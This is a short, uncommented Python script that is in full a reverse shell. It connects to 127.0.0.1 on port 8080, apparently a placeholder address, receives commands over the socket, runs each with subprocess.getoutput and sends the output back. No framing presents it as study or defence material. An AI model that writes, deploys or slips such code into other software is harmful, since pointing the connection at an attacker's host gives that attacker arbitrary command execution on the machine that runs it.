import socket
import subprocess

s = socket.socket()
s.connect(("127.0.0.1", 8080))

while True:
    cmd = s.recv(1024).decode()
    if not cmd:
        break
    output = subprocess.getoutput(cmd)
    s.send(output.encode())

s.close()